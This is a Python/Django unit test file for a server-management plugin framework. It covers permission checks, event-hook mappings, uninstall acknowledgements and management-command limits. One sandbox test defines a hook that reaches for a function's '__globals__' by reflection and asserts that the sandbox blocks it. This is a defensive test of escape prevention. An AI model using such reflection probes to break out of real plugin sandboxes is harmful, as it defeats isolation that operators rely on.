        """写权限不允许读模式。"""
        plugin = self._make_plugin(['file.write'])
        with self.assertRaises(PermissionError):
            plugin.write_file('test.txt', 'content', mode='r')

    def test_execute_command_requires_command_execute(self):
        """无 command.execute 权限时执行命令应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.execute_command(1, 'ls')

    def test_user_has_two_factor_requires_auth_two_factor(self):
        """无 auth.two_factor 权限时查询 2FA 状态应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.user_has_two_factor(self.admin_user.id)

    def test_verify_user_two_factor_requires_auth_two_factor(self):
        """无 auth.two_factor 权限时验证 2FA 应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.verify_user_two_factor(self.admin_user.id, '123456')

    def test_create_group_requires_group_manage(self):
        """无 group.manage 权限时创建集群应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.create_group('test-group')

    def test_create_distribution_task_requires_file_distribute(self):
        """无 file.distribute 权限时创建分发任务应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.create_distribution_task(1, [], '/tmp')

    def test_register_screen_hook_requires_screen_hook(self):
        """无 screen.hook 权限时注册大屏 Hook 应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.register_screen_hook('transform_data', {})

    def test_kill_node_process_requires_node_command(self):
        """无 node.command 权限时终止节点进程应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.kill_node_process('uuid', 1234)

    def test_send_to_node_sync_requires_node_command(self):
        """无 node.command 权限时同步下发节点命令应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.send_to_node_sync('uuid', 'reboot')

    @patch('src.apps.plugin.base.default_plugin_rpc.invoke')
    def test_send_to_node_sync_uses_node_command_bus(self, mock_invoke):
        """同步下发应经插件 RPC 通道派发签名 action。"""
        plugin = self._make_plugin(['node.command'])

        plugin.send_to_node_sync('uuid', 'reboot', {'force': True})

        mock_invoke.assert_called_once_with(
            'uuid',
            plugin_id='test',
            action='plugin:test:reboot',
            payload={'force': True},
        )

    def test_set_node_alarm_requires_node_command(self):
        """无 node.command 权限时设置节点告警应被拒绝。"""
        plugin = self._make_plugin([])
        with self.assertRaises(PermissionError):
            plugin.set_node_alarm('uuid', {})


class AutoSubscribeHookTests(BaseTestCase):
    """测试 _auto_subscribe_hooks 自动订阅被重写的 Hook"""

    def setUp(self):
        """构造事件总线与注册表。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()

    def test_overridden_hooks_are_subscribed(self) -> None:
        """自动订阅必须使用 manifest 显式声明的事件白名单。"""
        ctx = PluginContext(
            plugin_id='test-concrete', event_bus=self.bus, registry=self.registry,
            permissions=['*'], plugin_dir='/tmp/test',
        )
        declared_events = (
            'node.online',
            'node.offline',
            'group.created',
            'command.executed',
        )
        ctx.manifest = {'events': list(declared_events)}
        plugin = ConcretePlugin()
        plugin.set_context(ctx)
        plugin.event_handlers = {
            'node.online': plugin.on_node_online,
            'node.offline': plugin.on_node_offline,
            'group.created': plugin.on_group_created,
            'command.executed': plugin.on_command_start,
        }
        plugin._auto_subscribe_hooks()

        # ConcretePlugin 重写了所有 hook, 所以应该全部订阅
        self.assertGreater(len(self.bus.get_subscribers('node.online')), 0)
        self.assertGreater(len(self.bus.get_subscribers('node.offline')), 0)
        self.assertGreater(len(self.bus.get_subscribers('group.created')), 0)
        self.assertGreater(len(self.bus.get_subscribers('command.executed')), 0)

    def test_non_overridden_hooks_not_subscribed(self):
        """未重写 Hook 的插件不应自动订阅。"""
        ctx = PluginContext(
            plugin_id='no-hooks', event_bus=self.bus, registry=self.registry,
            permissions=['*'], plugin_dir='/tmp/test',
        )
        plugin = PluginWithoutHooks()
        plugin.set_context(ctx)
        plugin._auto_subscribe_hooks()

        self.assertEqual(len(self.bus.get_subscribers('node.online')), 0)
        self.assertEqual(len(self.bus.get_subscribers('group.created')), 0)

class HookEventMapTests(BaseTestCase):
    """测试 HOOK_EVENT_MAP 包含所有必要的映射"""

    def test_all_node_hooks_mapped(self):
        """节点 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_node_online', HOOK_EVENT_MAP)
        self.assertIn('on_node_offline', HOOK_EVENT_MAP)
        self.assertIn('on_node_alarm', HOOK_EVENT_MAP)
        self.assertIn('on_node_alarm_resolved', HOOK_EVENT_MAP)
        self.assertIn('on_node_info_updated', HOOK_EVENT_MAP)
        self.assertIn('on_node_usage_updated', HOOK_EVENT_MAP)

    def test_all_user_hooks_mapped(self):
        """用户 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_user_login', HOOK_EVENT_MAP)
        self.assertIn('on_user_logout', HOOK_EVENT_MAP)

    def test_all_system_hooks_mapped(self):
        """系统 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_setting_changed', HOOK_EVENT_MAP)
        self.assertIn('on_plugin_loaded', HOOK_EVENT_MAP)
        self.assertIn('on_plugin_unloaded', HOOK_EVENT_MAP)

    def test_all_group_hooks_mapped(self):
        """集群 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_group_created', HOOK_EVENT_MAP)
        self.assertIn('on_group_updated', HOOK_EVENT_MAP)
        self.assertIn('on_group_deleted', HOOK_EVENT_MAP)

    def test_all_command_hooks_mapped(self):
        """命令 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_command_start', HOOK_EVENT_MAP)
        self.assertIn('on_command_output', HOOK_EVENT_MAP)
        self.assertIn('on_command_complete', HOOK_EVENT_MAP)

    def test_all_file_hooks_mapped(self):
        """文件 Hook 应全部有事件映射。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        self.assertIn('on_file_distribution_created', HOOK_EVENT_MAP)
        self.assertIn('on_file_download_success', HOOK_EVENT_MAP)
        self.assertIn('on_file_download_failure', HOOK_EVENT_MAP)

    def test_hook_event_names_are_valid(self):
        """映射的事件名应全部合法。"""
        from src.apps.plugin.base import HOOK_EVENT_MAP
        bus = EventBus()
        for hook_name, event_name in HOOK_EVENT_MAP.items():
            self.assertTrue(
                bus.is_valid_event_name(event_name),
                f"HOOK_EVENT_MAP['{hook_name}'] = '{event_name}' is not a valid event name"
            )


class PluginUninstallAckTests(BaseTestCase):
    """插件卸载确认（ACK）流程测试。"""
    def setUp(self):
        """重置并获取插件管理器单例。"""
        super().setUp()
        from src.apps.plugin.core.manager import PluginManager
        PluginManager.reset()
        from src.apps.plugin.core.manager import plugin_manager as manager
        self.manager = manager
        self.addCleanup(PluginManager.reset)

    def test_success_ack_completes_and_deletes_after_all_nodes_confirm(self):
        """全部节点确认后应完成并删除插件。"""
        from django.core.cache import cache
        from src.apps.plugin.models import Plugin

        self.create_plugin(name='ack-plugin', status='disabled')
        self.manager._save_uninstall_task('ack-plugin', ['node-a', 'node-b'], previous_status='disabled')
        task = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_ack-plugin')

        self.manager.handle_uninstall_result('ack-plugin', 'node-a', True, request_id=task['request_id'])
        self.assertTrue(Plugin.objects.filter(name='ack-plugin').exists())

        self.manager.handle_uninstall_result('ack-plugin', 'node-b', True, request_id=task['request_id'])

        progress = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_ack-plugin')
        self.assertEqual(progress['status'], 'completed')
        self.assertFalse(Plugin.objects.filter(name='ack-plugin').exists())

    def test_failed_ack_rolls_back_status_and_keeps_plugin_record(self):
        """确认失败应回滚状态并保留插件记录。"""
        from django.core.cache import cache
        from src.apps.plugin.models import Plugin

        self.create_plugin(name='failed-ack-plugin', status='uninstalling')
        self.manager._save_uninstall_task(
            'failed-ack-plugin',
            ['node-a'],
            previous_status='disabled',
        )
        task = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_failed-ack-plugin')

        self.manager.handle_uninstall_result(
            'failed-ack-plugin',
            'node-a',
            False,
            error='permission denied',
            request_id=task['request_id'],
        )

        plugin = Plugin.objects.get(name='failed-ack-plugin')
        progress = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_failed-ack-plugin')
        self.assertEqual(plugin.status, 'disabled')
        self.assertIn('permission denied', plugin.error_message)
        self.assertEqual(progress['status'], 'failed')
        self.assertTrue(Plugin.objects.filter(name='failed-ack-plugin').exists())

    def test_duplicate_ack_is_idempotent(self):
        """重复确认应幂等。"""
        from django.core.cache import cache

        self.create_plugin(name='duplicate-ack-plugin', status='disabled')
        self.manager._save_uninstall_task('duplicate-ack-plugin', ['node-a'], previous_status='disabled')
        task = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_duplicate-ack-plugin')

        self.manager.handle_uninstall_result('duplicate-ack-plugin', 'node-a', True, request_id=task['request_id'])
        self.manager.handle_uninstall_result('duplicate-ack-plugin', 'node-a', True, request_id=task['request_id'])

        progress = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_duplicate-ack-plugin')
        self.assertEqual(progress['processed_nodes'].count('node-a'), 1)

    def test_offline_node_is_rescheduled_without_marking_processed(self):
        """离线节点应重新排队且不标记已处理。"""
        from django.core.cache import cache

        self.create_plugin(name='offline-plugin', status='uninstalling')
        self.manager._save_uninstall_task('offline-plugin', ['node-a'], previous_status='disabled')
        task = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_offline-plugin')

        cache.set(f'{CACHE_KEY_PLUGIN_UNINSTALL}_offline-plugin', task)

        self.manager.mark_uninstall_node_offline('node-a')

        task = cache.get(f'{CACHE_KEY_PLUGIN_UNINSTALL}_offline-plugin')
        self.assertIn('node-a', task['offline_nodes'])
        self.assertIn('node-a', task['pending_nodes'])
        self.assertNotIn('node-a', task['sent_nodes'])
        self.assertNotIn('node-a', task['processed_nodes'])


class PluginV1SchemaModelTests(BaseTestCase):
    """插件 V1 manifest 与 schema 版本模型测试。"""
    def test_plugin_v1_manifest_fields_have_defaults(self):
        """V1 manifest 字段应有默认值。"""
        plugin = self.create_plugin(name='schema-default-plugin')

        self.assertEqual(plugin.manifest_version, 1)
        self.assertEqual(plugin.api_version, 1)
        self.assertEqual(plugin.validation_status, 'valid')
        self.assertEqual(plugin.validation_errors, [])

    def test_plugin_schema_version_unique_per_plugin_schema_and_version(self):
        """插件 schema 版本应按插件、名称与版本唯一。"""
        plugin = self.create_plugin(name='schema-version-plugin')
        PluginSchemaVersion.objects.create(
            plugin=plugin,
            schema_name='default',
            version=1,
            checksum='abc',
            status='applied',
        )

        self.assertTrue(PluginSchemaVersion.objects.filter(
            plugin=plugin,
            schema_name='default',
            version=1,
        ).exists())


class PluginManagementCommandBoundaryTests(BaseTestCase):
    """验证插件管理命令只能经显式清单声明执行。"""

    def test_normalize_management_command_requires_own_convention_module(self):
        """命令模块必须固定在插件自己的 backend.management.commands 下。"""
        from src.apps.plugin.core.management_commands import (
            normalize_management_command_definitions,
        )

        definitions = normalize_management_command_definitions([{
            'name': 'repair_rows',
            'module': 'backend.management.commands.repair_rows',
            'description': {
                'zh-CN': '修复插件数据',
                'en-US': 'Repair plugin data',
            },
        }])

        self.assertEqual(definitions[0].name, 'repair_rows')
        with self.assertRaisesRegex(ValueError, 'module 必须为'):
            normalize_management_command_definitions([{
                'name': 'repair_rows',
                'module': 'src.apps.command_tool.management.commands.repair_rows',
                'description': {
                    'zh-CN': '修复插件数据',
                    'en-US': 'Repair plugin data',
                },
            }])

    def test_execute_management_command_rejects_disabled_plugin(self):
        """禁用插件不得借管理命令入口执行任何代码。"""
        from django.core.management.base import CommandError

        from src.apps.plugin.core.management_commands import (
            execute_plugin_management_command,
        )

        plugin = self.create_plugin(name='disabled-command-plugin', status='disabled')

        with self.assertRaisesRegex(CommandError, '插件未启用'):
            execute_plugin_management_command(
                manager=object(),
                plugin_id=plugin.name,
                command_name='repair_rows',
                command_args=(),
                stdout=io.StringIO(),
                stderr=io.StringIO(),
            )

    def test_sdk_management_command_receives_plugin_service(self):
        """SDK 命令不得接收可直接访问宿主内部能力的适配器。"""
        from src.apps.plugin.core.management_commands import _management_command_plugin
        from src.plugin_sdk.service import PluginService

        service = PluginService("command-sdk")
        adapter = type("Adapter", (), {"sdk_service": service})()

        self.assertIs(_management_command_plugin(adapter), service)
        legacy = object()
        self.assertIs(_management_command_plugin(legacy), legacy)


class PluginRegistryTransactionalTests(TransactionBaseTestCase):
    """插件的沙箱执行会在线程池里访问数据库，需真实提交事务的用例。

    SQLite 的 ``transaction_mode=IMMEDIATE`` 让 ``TestCase`` 的事务持有写锁，
    沙箱线程读同一张表会得到 ``database table is locked``。把这类用例放到
    ``TransactionTestCase`` 语义下才能测出真实行为。
    """

    def setUp(self):
        """构造注册表实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.registry import PluginRegistry

        self.registry = PluginRegistry()

    def tearDown(self):
        """清理单例状态。"""
        _reset_singletons()
        super().tearDown()

    def _make_plugin(self, plugin_id='test-plugin'):
        """构造插件桩。"""
        mock_plugin = MagicMock()
        mock_plugin.plugin_id = plugin_id
        return mock_plugin

    def _make_context(self, plugin_id, permissions, sandbox_disabled=True):
        """构造插件上下文。"""
        from src.apps.plugin.base import PluginContext
        from src.apps.plugin.core.event_bus import EventBus

        return PluginContext(
            plugin_id=plugin_id,
            event_bus=EventBus(),
            registry=self.registry,
            permissions=permissions,
            plugin_dir=f'/tmp/{plugin_id}',
            sandbox_disabled=sandbox_disabled,
        )

    def test_trigger_plugin_hook_allows_django_orm_internals_but_blocks_plugin_reflection(self):
        """沙箱 hook 可正常使用 Django ORM，但插件反射取 globals 被拒绝。"""
        from src.apps.node_manager.models import Node
        from src.apps.plugin.core.sandbox import PluginExecutionError

        target = self._make_plugin('target')
        target_ctx = self._make_context('target', ['plugin.hook'], sandbox_disabled=False)
        node = self.create_node(name='hook-orm-node')
        namespace = {
            '__name__': 'plugins.target.backend',
            'Node': Node,
        }
        exec(
            'def orm_hook(payload):\n'
            '    return Node.objects.filter(uuid=payload["uuid"]).first().name\n'
            '\n'
            'def reflect_hook(payload):\n'
            '    return getattr(reflect_hook, "__globals__")\n',
            namespace,
        )

        self.registry.register_plugin(target, target_ctx)
        self.registry.register_plugin_hook('target', 'orm_query', namespace['orm_hook'])
        self.registry.register_plugin_hook('target', 'reflect', namespace['reflect_hook'])
        self.create_plugin(name='target', status='enabled')

        result = self.registry.trigger_plugin_hook(
            'system',
            'target',
            'orm_query',
            {'uuid': str(node.uuid)},
        )

        self.assertEqual(result, 'hook-orm-node')
        with self.assertRaises(PluginExecutionError):
            self.registry.trigger_plugin_hook('system', 'target', 'reflect', {})
